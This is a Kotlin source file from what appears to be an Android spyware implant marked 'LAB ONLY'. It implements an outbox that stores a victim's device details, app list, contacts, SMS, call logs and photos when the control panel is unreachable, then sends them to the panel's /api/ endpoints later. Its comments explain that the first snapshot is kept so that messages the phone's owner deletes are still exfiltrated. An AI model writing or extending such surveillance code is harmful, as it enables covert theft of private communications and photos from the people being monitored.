package com.lab.ctrl

import android.content.Context
import java.io.File

/**
 * LAB ONLY — what the phone keeps when the panel is unreachable.
 *
 * Without this, a failed upload is simply retried from the live data on the next
 * cycle, which is fine until something changes in between: delete an SMS while the
 * panel is down and it never reaches the panel at all. So a failed POST drops the
 * payload here first, and every cycle starts by trying to deliver what is waiting.
 *
 * Two policies, on purpose:
 *   - snapshots (device, apps, contacts, sms, calllog): FIRST write wins. The state
 *     at the moment the panel went away is the interesting one; later cycles would
 *     only overwrite it with a state that has already lost whatever was deleted.
 *   - photos: every failed batch is kept separately, because each batch is new data
 *     (the cursor does not advance until a batch is delivered).
 */
object Outbox {

    private const val MAX_FILES = 300
    private const val MAX_BYTES = 48L * 1024 * 1024      // keep the app small

    private fun dir(ctx: Context): File {
        val d = File(ctx.filesDir, "outbox")
        if (!d.exists()) d.mkdirs()
        return d
    }

    /** "/api/sms" -> "sms" */
    private fun bucket(path: String): String =
        path.trim('/').removePrefix("api/").replace('/', '-')

    /** Save a payload that could not be delivered. Safe to call repeatedly. */
    @Synchronized
    fun queue(ctx: Context, path: String, body: String) {
        val d = dir(ctx)
        val b = bucket(path)
        if (b.isEmpty() || body.isEmpty()) return

        val f = if (b == "photos") {
            File(d, System.currentTimeMillis().toString() + "-photos.json")
        } else {
            val snap = File(d, "0-" + b + ".json")
            if (snap.exists()) return          // first write wins for snapshots
            snap
        }

        try {
            f.writeText(body)
        } catch (_: Exception) {
            return
        }
        prune(d)
    }

    /** How many payloads are waiting. */
    @Synchronized
    fun pending(ctx: Context): Int = dir(ctx).listFiles()?.size ?: 0

    /**
     * Try to deliver everything queued, oldest first. Stops at the first failure so
     * order is preserved and a still-offline panel is not hammered N times.
     */
    @Synchronized
    fun flush(ctx: Context): Int {
        val d = dir(ctx)
        val files = d.listFiles()?.sortedBy { it.name } ?: return 0
        var sent = 0
        for (f in files) {
            val name = f.name
            val dash = name.indexOf('-')
            if (dash < 0 || !name.endsWith(".json")) {
                f.delete()
                continue
            }
            val b = name.substring(dash + 1).removeSuffix(".json")
            val body = try {
                f.readText()
            } catch (_: Exception) {
                null
            }
            if (body == null || body.isEmpty()) {
                f.delete()
                continue
            }
            try {
                Http.send(ctx, "/api/" + b, body)
                f.delete()
                sent++
            } catch (_: Exception) {
                break                      // still offline — keep the rest
            }
        }
        return sent
    }

    /** Drop the oldest files when the queue grows past the caps. */
    private fun prune(d: File) {
        val files = d.listFiles()?.sortedBy { it.name } ?: return
        var total = 0L
        for (f in files) total += f.length()
        var i = 0
        while (i < files.size - 1 && (files.size - i > MAX_FILES || total > MAX_BYTES)) {
            total -= files[i].length()
            files[i].delete()
            i++
        }
    }
}
